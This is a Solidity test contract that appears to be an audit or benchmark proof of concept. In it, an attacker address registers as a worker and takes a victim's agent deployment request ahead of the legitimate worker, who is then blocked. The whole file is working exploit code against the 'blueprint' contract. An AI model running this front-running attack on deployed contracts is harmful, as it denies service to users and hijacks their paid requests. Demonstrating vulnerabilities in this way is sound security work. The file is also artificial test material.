// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_446_L05_r1 is ExhibitHarness {
    address constant LEGIT_WORKER = address(0xB0B);
    address constant ATTACKER = address(0xBAD);
    address constant VICTIM = address(0xCAFE);

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _fundVictim() private {
        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), type(uint256).max);
    }

    function _createRequest(bytes32 pid) private returns (bytes32 requestID) {
        vm.prank(VICTIM);
        requestID = blueprint.createAgentWithToken(
            pid, "base64Proposal", address(0), "serverURL", address(mockToken)
        );
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _victim(VICTIM);
        _attacker(ATTACKER);
        _protocol(address(blueprint));

        _setupPayment();
        _fundVictim();

        // Attacker registers as a worker
        vm.prank(ATTACKER);
        blueprint.setWorkerPublicKey(hex"1234");

        // Create two issued deployment requests
        bytes32 pidA = bytes32(uint256(0xA1));
        bytes32 pidB = bytes32(uint256(0xB2));
        bytes32 reqA = _createRequest(pidA);
        bytes32 reqB = _createRequest(pidB);

        // Before probe: legitimate worker picks up request A
        vm.prank(LEGIT_WORKER);
        bool okBefore = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pidA, reqA)
        );
        assertTrue(okBefore, "legit worker should pick up request A");

        // Attack: attacker picks up request B
        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(pidB, reqB);

        // After probe: legitimate worker tries request B, should revert
        vm.prank(LEGIT_WORKER);
        bool okAfter = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pidB, reqB)
        );
        assertFalse(okAfter, "legit worker should be blocked from request B");
    }
}
